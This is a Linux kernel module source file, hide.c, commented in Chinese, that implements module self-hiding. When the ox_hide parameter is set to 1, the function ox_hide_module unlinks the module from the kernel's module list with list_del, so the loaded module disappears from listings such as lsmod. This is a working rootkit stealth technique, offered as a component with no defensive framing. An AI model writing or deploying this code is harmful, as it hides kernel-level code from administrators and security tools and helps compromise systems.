/* hide.c —— 模块自隐藏 */

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kobject.h>
#include <linux/list.h>
#include <linux/version.h>

#include "hide.h"

static int ox_hide = 0;
module_param(ox_hide, int, 0644);
MODULE_PARM_DESC(ox_hide, "1=从 module 链表摘除(依赖 struct module 布局, 跨小版本有风险), 0=不隐藏(默认)");

void ox_hide_module(void)
{
	if (!ox_hide)
		return;

	list_del(&THIS_MODULE->list);
}
